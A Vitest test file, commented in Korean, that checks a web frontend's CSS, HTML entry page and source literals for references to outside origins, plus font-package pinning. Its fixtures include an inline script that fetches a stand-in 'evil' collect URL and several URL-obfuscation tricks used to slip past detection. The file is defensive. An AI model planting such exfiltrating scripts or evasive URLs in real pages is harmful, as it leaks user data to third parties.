// 출하물이 가리키는 출처의 **술어와 실물**을 함께 잠근다.
//
// 두 층이다: 아래 `describe` 넷은 술어 자신을 합성 표본으로 재고(음성 대조 포함), 마지막 하나는
// **저장소의 실제 파일**을 그 술어로 읽는다. 술어만 재면 그 술어가 아무것도 보지 않는 날을 모르고,
// 실물만 재면 왜 붉은지 모른다.
import { readFileSync, readdirSync } from 'node:fs';
import { join, resolve } from 'node:path';

import { describe, expect, it } from 'vitest';

import {
  ALLOWED_CSS_IMPORTS,
  FONT_ASSET_DIR,
  FONT_ASSET_EXTENSION,
  FONT_PACKAGE,
  FONT_STYLESHEET_PATH,
  FONT_STYLESHEET_SPECIFIER,
  LAYER_ORDER,
  OUR_REMOTE_ORIGINS,
  cssImportsOf,
  declaredFontAssetCount,
  layerFirstIndexOf,
  layerOrderOffender,
  literalTextsOf,
  remoteCssOffenders,
  ENTRY_DOCUMENT_SHAPE,
  UNREADABLE_VALUE,
  assembledOriginFragments,
  builtDocumentShape,
  cssOutsideFindings,
  cssValueCandidates,
  documentShapeOf,
  htmlAttributeCandidates,
  htmlOutsideFindings,
  inlineScriptOrStyleText,
  originFindingsOf,
  resolvedOutsideOrigin,
  remoteHtmlOrigins,
  remoteOriginsOf,
  versionPinViolation,
} from './shipped-origins.mjs';

const webRoot = resolve(import.meta.dirname, '..');
const srcDir = resolve(webRoot, 'src');

/** `src/**` 전수 — 모집단을 디렉터리 걷기로 든다(열거하면 새 파일이 조용히 빠진다). */
function sourceFilesIn(dir) {
  const found = [];
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    if (entry.isDirectory()) {
      for (const nested of sourceFilesIn(resolve(dir, entry.name))) {
        found.push(join(entry.name, nested));
      }
      continue;
    }
    if (/\.test\.tsx?$/u.test(entry.name)) {
      continue;
    }
    if (/\.(tsx?|css)$/u.test(entry.name)) {
      found.push(entry.name);
    }
  }
  return found.sort();
}

describe('스타일시트의 @import 지정자', () => {
  it('꼴 둘을 읽는다 — 글자 그대로와 url() 꼴', () => {
    expect(cssImportsOf("@import 'tailwindcss' source(none);")).toStrictEqual(['tailwindcss']);
    expect(cssImportsOf('@import url("https://example.test/a.css");')).toStrictEqual([
      'https://example.test/a.css',
    ]);
    expect(cssImportsOf('@import url(./a.css);')).toStrictEqual(['./a.css']);
  });

  it('여러 줄을 전수로 센다 — 하나만 읽고 멈추지 않는다', () => {
    expect(cssImportsOf("@import 'a';\n@import 'b';\n@import 'c';")).toStrictEqual(['a', 'b', 'c']);
  });

  it('@import 가 없으면 빈 배열이다 — 음성 대조', () => {
    expect(cssImportsOf('.a { color: red }')).toStrictEqual([]);
  });
});

describe('바깥 출처 읽기', () => {
  it('스킴이 있는 URL 을 출처로 접는다 — 경로는 버린다', () => {
    expect([...remoteOriginsOf('url(https://Cdn.Example.test/a/b.woff2)')]).toStrictEqual([
      'https://cdn.example.test',
    ]);
  });

  it('프로토콜 상대 URL 도 센다 — 스킴만 지워도 같은 바깥이다', () => {
    expect([...remoteOriginsOf('url(//cdn.example.test/a.css)')]).toStrictEqual(['//cdn.example.test']);
  });

  it('우리 출처의 루트 상대 경로는 바깥이 아니다 — 음성 대조', () => {
    expect([...remoteOriginsOf('url(/assets/PretendardVariable.subset.0-abc.woff2)')]).toStrictEqual([]);
    expect([...remoteOriginsOf('url(./a.woff2)')]).toStrictEqual([]);
  });

  it('출하 CSS 의 위반은 @import 와 바깥 출처 둘을 함께 든다', () => {
    const offenders = remoteCssOffenders("@import url('https://cdn.example.test/a.css');");
    expect(offenders).toContain('@import https://cdn.example.test/a.css');
    expect(offenders).toContain('https://cdn.example.test');
  });

  it('펼쳐진 CSS 는 위반이 0 이다 — 음성 대조', () => {
    expect(remoteCssOffenders('@font-face{src:url(/assets/a-abc.woff2)}')).toStrictEqual([]);
  });
});

describe('진입 문서의 바깥 출처 — 전문에서', () => {
  it('바깥을 가리키는 script·link 를 센다', () => {
    expect(remoteHtmlOrigins('<script src="https://cdn.example.test/a.js"></script>')).toStrictEqual([
      'https://cdn.example.test',
    ]);
    expect(remoteHtmlOrigins('<link rel="stylesheet" href="//cdn.example.test/a.css" />')).toStrictEqual([
      '//cdn.example.test',
    ]);
  });

  /**
   * **열거가 지나보낸 둘**(수정 라운드 1 — cr r1 M-2 의 변이). 인라인 스크립트와 `use` 의 주소는
   * 속성 다섯 어디에도 들지 않았는데, 둘 다 적재가 **저절로** 바깥을 부르는 꼴이다.
   */
  it('인라인 스크립트와 use 의 주소도 센다 — 속성 열거가 지나보낸 자리', () => {
    expect(remoteHtmlOrigins('<script>fetch("https://evil.example.test/collect")</script>')).toStrictEqual([
      'https://evil.example.test',
    ]);
    expect(remoteHtmlOrigins('<svg><use href="https://evil.example.test/s.svg#i" /></svg>')).toStrictEqual([
      'https://evil.example.test',
    ]);
  });

  /**
   * **면제가 없다**(cr r2 D-22′). 앞 판은 `<a href>` 의 값을 비웠고, 그 면제가 글자라 그 꼴로
   * 위장한 문자열이 함께 비워졌다 — 아래 둘이 그 변이다.
   */
  it('앵커 꼴로 위장한 문자열도 센다 — 면제가 없다', () => {
    expect(remoteHtmlOrigins('<script>go("<a href=\'https://evil.example.test/x\'>")</script>')).toStrictEqual([
      'https://evil.example.test',
    ]);
    expect(remoteHtmlOrigins('<!-- <a href="https://evil.example.test/x">메모</a> -->')).toStrictEqual([
      'https://evil.example.test',
    ]);
  });

  it('사람이 눌러서 가는 링크도 이제 센다 — 오늘 이 문서에는 링크가 없다', () => {
    expect(remoteHtmlOrigins('<a href="https://www.g2b.go.kr/x">열기</a>')).toStrictEqual([
      'https://www.g2b.go.kr',
    ]);
  });

  it('우리 출처의 상대 주소는 위반이 아니다 — 음성 대조', () => {
    expect(remoteHtmlOrigins('<a href="/notices/1">열기</a><img src="/logo.svg" />')).toStrictEqual([]);
  });

  it('우리 출처의 진입 스크립트는 위반이 아니다 — 음성 대조', () => {
    expect(remoteHtmlOrigins('<script type="module" src="/src/main.tsx"></script>')).toStrictEqual([]);
  });
});

describe('조립된 주소', () => {
  it('호스트가 빈 스킴 조각을 센다 — 템플릿 머리와 이어 붙이는 첫 토막', () => {
    expect(assembledOriginFragments('const u = `https://${host}/collect`;')).toStrictEqual(['https://']);
    expect(assembledOriginFragments("const u = 'https://' + host;")).toStrictEqual(['https://']);
  });

  it('호스트가 따라오면 이 축이 아니다 — 그 쪽은 출처 집합이 센다', () => {
    expect(assembledOriginFragments('https://www.g2b.go.kr/link')).toStrictEqual([]);
  });

  /**
   * **일부러 세지 않는 꼴**(cr r2 L-8). 프로토콜 상대 조각을 위반으로 세면 이 저장소의 **방어
   * 자체**가 붉는다 — 되돌아갈 주소 가드가 그 꼴을 막으려고 같은 글자를 리터럴로 쓴다.
   */
  it('프로토콜 상대 조각은 이 축이 보지 않는다 — 방어가 그 글자를 쓴다', () => {
    expect(assembledOriginFragments("raw.startsWith('//')")).toStrictEqual([]);
    expect(assembledOriginFragments('//')).toStrictEqual([]);
  });

  it('스킴 꼴이 아닌 글자에는 붉지 않는다 — 음성 대조', () => {
    for (const sample of ['a/b/c', '/assets/x.woff2', '//cdn.example.test', 'ratio 3:1', 'key: value']) {
      expect(assembledOriginFragments(sample), sample).toStrictEqual([]);
    }
  });
});

describe('출하 CSS 의 레이어 차례', () => {
  it('이름이 처음 나온 자리가 차례다 — 블록의 물리적 위치가 아니다', () => {
    const first = layerFirstIndexOf('@layer base{a{}}@layer components;@layer utilities{b{}}@layer components{c{}}');
    expect(first.get('base')).toBeLessThan(first.get('components'));
    expect(first.get('components')).toBeLessThan(first.get('utilities'));
  });

  it('쉼표로 적은 선언문의 이름 전수를 읽는다', () => {
    const first = layerFirstIndexOf('@layer theme, base, components, utilities;');
    expect([...first.keys()]).toStrictEqual(['theme', 'base', 'components', 'utilities']);
  });

  it('base → components → utilities 차례면 통과다', () => {
    expect(layerOrderOffender('@layer base{}@layer components{}@layer utilities{}')).toBeUndefined();
  });

  it('components 가 base 앞에 서면 위반이다 — 리디자인이 들어온 그 상태다', () => {
    const offender = layerOrderOffender('@layer components;@layer theme{}@layer base{}@layer utilities{}');
    expect(offender).toMatch(/차례가 어긋났다/u);
    expect(offender).toContain('components');
  });

  it('utilities 가 components 앞에 서면 위반이다 — 반대 방향도 센다', () => {
    expect(layerOrderOffender('@layer base{}@layer utilities{}@layer components{}')).toMatch(/차례가 어긋났다/u);
  });

  it('이름 하나가 없으면 위반이다 — 없는 층은 차례를 말할 수 없다', () => {
    expect(layerOrderOffender('@layer base{}@layer utilities{}')).toMatch(/선언이 없다/u);
    expect(layerOrderOffender('.a{color:red}')).toMatch(/선언이 없다/u);
  });

  it('차례의 축은 셋이다 — 늘리거나 줄이면 그것은 설계 변경이다', () => {
    expect(LAYER_ORDER).toStrictEqual(['base', 'components', 'utilities']);
  });
});

describe('글자 리터럴 모집단', () => {
  it('문자열 · 템플릿 조각 · JSX 텍스트를 모은다', () => {
    const texts = literalTextsOf(
      'const a = "https://a.test"; const b = `앞 ${a} 뒤`; const c = <p>본문</p>;',
      'sample.tsx',
    );
    expect(texts).toContain('https://a.test');
    expect(texts).toContain('앞 ');
    expect(texts).toContain(' 뒤');
    expect(texts).toContain('본문');
  });

  it('주석은 모집단 밖이다 — 바깥 주소를 설명하는 문장에 붉지 않는다', () => {
    const texts = literalTextsOf('// https://cdn.example.test 를 쓰지 않는다\nconst a = 1;', 'sample.ts');
    expect(texts.flatMap((one) => [...remoteOriginsOf(one)])).toStrictEqual([]);
  });
});

describe('서체 자산 수와 판 고정', () => {
  it('선언한 url() 수를 센다', () => {
    expect(declaredFontAssetCount('@font-face{src:url(a.woff2)}@font-face{src:url(b.woff2)}')).toBe(2);
  });

  it('선언이 0 이면 던진다 — 읽지 못한 파일을 0 으로 세지 않는다', () => {
    expect(() => declaredFontAssetCount('')).toThrow(/0 이다/u);
  });

  it('범위 표기는 위반이고 정확한 판은 통과다', () => {
    expect(versionPinViolation('1.3.9')).toBeUndefined();
    for (const spec of ['^1.3.9', '~1.3.9', '1.3.x', '>=1.3.9', 'latest', '', undefined]) {
      expect(versionPinViolation(spec), String(spec)).toBeDefined();
    }
  });
});

/**
 * **해석으로 판정한다**(cr r2 verifier F-1 · D-25). 아래 네 꼴은 브라우저가 바깥으로 풀지만 글자
 * 술어는 세지 못했고, 그 가운데 둘은 실제로 출하물에 실렸다(verifier 의 M1 · H1~H3).
 */
describe('값 하나의 출처 — 해석', () => {
  it.each([
    ['프로토콜 상대의 IP', '//203.0.113.7/a.png', 'https://203.0.113.7'],
    ['점 없는 호스트', '//intranet/a.png', 'https://intranet'],
    ['역빗금', 'https:\\\\evil.example/a.css', 'https://evil.example'],
    ['빗금을 줄인 교차 스킴', 'http:/evil.example/a.js', 'http://evil.example'],
    ['대문자 스킴', 'HTTPS://evil.example', 'https://evil.example'],
    ['주소 안의 탭', 'https://evil.\texample', 'https://evil.example'],
  ])('%s 는 바깥이다', (_name, value, origin) => {
    expect(resolvedOutsideOrigin(value)).toBe(origin);
  });

  it.each([
    ['루트 상대 자산', '/assets/Pretendard.woff2'],
    ['같은 자리', './a.css'],
    ['조각', '#root'],
    ['자료를 품은 주소', 'data:image/svg+xml;base64,AAAA'],
    ['전자우편', 'mailto:a@example.test'],
    ['주소가 아닌 글', '아직 지원하지 않는 조건'],
  ])('%s 는 바깥이 아니다 — 음성 대조', (_name, value) => {
    expect(resolvedOutsideOrigin(value)).toBeUndefined();
  });

  it('읽지 못한 값은 위반이다 — 다만 우리 원문의 리터럴 축에서는 끈다', () => {
    expect(resolvedOutsideOrigin('https://')).toBe(UNREADABLE_VALUE);
    // 되돌아갈 주소를 거르는 가드가 이 글자를 리터럴로 쓴다 — 그 축에서 「읽지 못함」은
    // 「주소가 아님」과 같은 뜻이고, 조각은 [assembledOriginFragments] 가 문다.
    expect(resolvedOutsideOrigin('//', { unreadableIsOutside: false })).toBeUndefined();
    expect(assembledOriginFragments("'https://' + host")).toStrictEqual(['https://']);
  });

  it('합집합은 조이기만 한다 — 긴 글 가운데 박힌 주소는 글자 술어가 잡는다', () => {
    expect(originFindingsOf('설명 가운데 https://evil.example/a 가 있다')).toStrictEqual(['https://evil.example']);
    expect(originFindingsOf('//203.0.113.7/a.png')).toStrictEqual(['https://203.0.113.7']);
  });
});

describe('스타일시트의 후보', () => {
  it('`url()` 의 값과 따옴표 문자열이 후보다', () => {
    const candidates = cssValueCandidates('a{background:url(//203.0.113.7/a.png)} b{src:local("X"),url( /x.woff2 )}');
    expect(candidates).toStrictEqual(['//203.0.113.7/a.png', '/x.woff2', 'X']);
  });

  it.each([
    ['프로토콜 상대의 IP', 'a{background:url(//203.0.113.7/a.png)}'],
    ['url() 없는 문자열', 'a{background:image-set("//203.0.113.7/a.png" 1x)}'],
  ])('%s 는 위반이다', (_name, css) => {
    expect(cssOutsideFindings(css)).toHaveLength(1);
  });

  it('역빗금이 든 후보는 해석하지 않고 위반이다', () => {
    expect(cssOutsideFindings('a{background:url("https:\\2f\\2f evil.example/a.png")}')[0]).toMatch(/역빗금/u);
  });

  it('우리 자산과 글자는 위반이 아니다 — 음성 대조', () => {
    expect(cssOutsideFindings('a{background:url(/assets/x.woff2)} b{content:"열기"}')).toStrictEqual([]);
  });
});

describe('진입 문서의 꼴', () => {
  const page = (head) => `<!doctype html><html lang="ko"><head>${head}</head><body><div id="root"></div></body></html>`;

  it('모든 요소의 모든 속성값이 후보다 — 이름을 고르지 않는다', () => {
    const candidates = htmlAttributeCandidates(page('<link rel="preconnect" href="https://evil.example" />'));
    expect(candidates.map((one) => `${one.element}@${one.name}`)).toContain('link@rel');
    expect(htmlOutsideFindings(page('<link rel="preconnect" href="https://evil.example" />'))).toHaveLength(2);
  });

  it.each([
    ['연결 힌트의 역빗금', '<link rel="preconnect" href="https:\\\\evil.example" />'],
    ['문자 참조로 적은 빗금', '<link rel="stylesheet" href="https:&#47;&#47;evil.example/a.css" />'],
    ['프로토콜 상대의 IP', '<script src="//198.51.100.4/a.js"></script>'],
  ])('%s 도 잡는다 — 해석기가 푼다', (_name, markup) => {
    expect(htmlOutsideFindings(page(markup)).length).toBeGreaterThan(0);
  });

  it('인라인 스크립트·스타일의 글자를 센다', () => {
    expect(inlineScriptOrStyleText(page('<script>go()</script>'))).toBe('go()');
    expect(inlineScriptOrStyleText(page('<title>x</title>'))).toBe('');
  });

  it('꼴은 (요소 · 속성 이름) 다중집합이다 — 값은 들지 않는다', () => {
    const one = documentShapeOf(page('<script type="module" src="/a.js"></script>'));
    const two = documentShapeOf(page('<script type="module" src="/b.js"></script>'));
    expect(one).toStrictEqual(two);
    expect(documentShapeOf(page('<script type="module" src="/a.js" async></script>'))).not.toStrictEqual(one);
  });

  it('번들러가 더하는 꼴은 원문의 꼴에서 센다', () => {
    const built = builtDocumentShape();
    expect(built).not.toContain('script[src type]');
    expect(built).toContain('link[crossorigin href rel]');
    expect(built).toHaveLength(ENTRY_DOCUMENT_SHAPE.length + 1);
    expect(() => builtDocumentShape(['body'], { removed: ['head'], added: [] })).toThrow();
  });
});

describe('저장소의 실물', () => {
  const files = sourceFilesIn(srcDir);

  it('모집단이 비지 않았다 — 아래 단언이 공허해지는 자리다', () => {
    expect(files.length).toBeGreaterThan(50);
    expect(files.filter((one) => one.endsWith('.css')).length).toBeGreaterThan(0);
  });

  it('스타일시트가 들이는 것은 틀 하나와 서체 하나다', () => {
    const imports = files
      .filter((one) => one.endsWith('.css'))
      .flatMap((one) => cssImportsOf(readFileSync(resolve(srcDir, one), 'utf8')));
    expect([...imports].sort()).toStrictEqual([...ALLOWED_CSS_IMPORTS].sort());
  });

  it('우리 원문이 적은 바깥 출처는 나라장터 하나다', () => {
    const origins = new Set();
    let candidates = 0;
    for (const one of files) {
      const text = readFileSync(resolve(srcDir, one), 'utf8');
      // CSS 는 글자 전수를 보고, TS·TSX 는 **글자 리터럴**만 본다(주석은 모집단 밖이다).
      const samples = one.endsWith('.css') ? [text] : literalTextsOf(text, one);
      for (const sample of samples) {
        candidates += 1;
        // **해석과 글자의 합집합**(cr r2 verifier F-1 · D-26). 리터럴 축에서는 「읽지 못함」을
        // 위반으로 세지 않는다 — 그 사유는 그 함수의 설명에 있다.
        for (const origin of originFindingsOf(sample, { unreadableIsOutside: false })) {
          origins.add(origin);
        }
      }
    }
    expect(candidates, '후보가 비면 아래 등식이 공허하다').toBeGreaterThan(1000);
    expect([...origins].sort()).toStrictEqual([...OUR_REMOTE_ORIGINS].sort());
  });

  it('우리 스타일시트의 후보가 바깥을 가리키지 않는다 — 역빗금도 없다', () => {
    const candidates = [];
    const findings = [];
    for (const one of files.filter((name) => name.endsWith('.css'))) {
      const text = readFileSync(resolve(srcDir, one), 'utf8');
      candidates.push(...cssValueCandidates(text));
      findings.push(...cssOutsideFindings(text).map((line) => `${one}: ${line}`));
    }
    expect(candidates.length, '후보가 비면 위 단언이 공허하다').toBeGreaterThan(5);
    expect(findings).toStrictEqual([]);
  });

  it('진입 문서가 바깥을 가리키지 않는다 — 해석과 글자의 합집합', () => {
    const html = readFileSync(resolve(webRoot, 'index.html'), 'utf8');
    expect(htmlAttributeCandidates(html).length, '후보가 비면 아래가 공허하다').toBeGreaterThan(5);
    expect(htmlOutsideFindings(html)).toStrictEqual([]);
  });

  /**
   * **문서의 꼴을 정본으로 잠근다**(D-28). 연결 힌트(`preconnect`·`dns-prefetch`)는 요청을 내지
   * 않아 여정의 감시가 보지 못한다 — 요소나 속성을 더하려면 정본을 고치는 diff 가 남는다.
   */
  it('진입 문서의 꼴이 정본과 같고 인라인 글자가 없다', () => {
    const html = readFileSync(resolve(webRoot, 'index.html'), 'utf8');
    expect(documentShapeOf(html)).toStrictEqual([...ENTRY_DOCUMENT_SHAPE].sort());
    expect(inlineScriptOrStyleText(html)).toBe('');
  });

  /**
   * **주소를 조립하는 꼴도 없다**(수정 라운드 1 — cr r1 M-3). 바깥 출처의 집합 등식은 `://` 뒤에
   * 글자가 있어야 세므로, 조립하는 한 줄이 그 등식을 지나갔다.
   */
  it('우리 원문이 주소를 조립하지 않는다', () => {
    const fragments = [];
    for (const one of files) {
      const text = readFileSync(resolve(srcDir, one), 'utf8');
      const samples = one.endsWith('.css') ? [text] : literalTextsOf(text, one);
      for (const sample of samples) {
        for (const found of assembledOriginFragments(sample)) {
          fragments.push(`${one}: ${found}`);
        }
      }
    }
    expect(fragments).toStrictEqual([]);
  });

  it('서체 패키지는 정확한 판이고 자물쇠가 무결성 해시를 든다', () => {
    const manifest = JSON.parse(readFileSync(resolve(webRoot, 'package.json'), 'utf8'));
    expect(versionPinViolation(manifest.dependencies?.[FONT_PACKAGE])).toBeUndefined();

    const lock = JSON.parse(readFileSync(resolve(webRoot, 'package-lock.json'), 'utf8'));
    const entry = lock.packages?.[`node_modules/${FONT_PACKAGE}`];
    expect(entry?.version).toBe(manifest.dependencies[FONT_PACKAGE]);
    expect(entry?.integrity).toMatch(/^sha\d+-/u);
  });

  it('설치본의 스타일시트와 자산 디렉터리가 그 자리에 있다', () => {
    const stylesheet = readFileSync(resolve(webRoot, 'node_modules', FONT_PACKAGE, FONT_STYLESHEET_PATH), 'utf8');
    const declared = declaredFontAssetCount(stylesheet);
    const assets = readdirSync(resolve(webRoot, 'node_modules', FONT_PACKAGE, FONT_ASSET_DIR));

    // 선언한 수와 **디스크의 파일 수**가 같다 — 둘 중 하나만 보면 부분집합이 갈린 판을 지나간다.
    expect(assets.filter((one) => one.endsWith(`.${FONT_ASSET_EXTENSION}`))).toHaveLength(declared);
    expect(FONT_STYLESHEET_SPECIFIER).toBe(`${FONT_PACKAGE}/${FONT_STYLESHEET_PATH}`);
  });
});
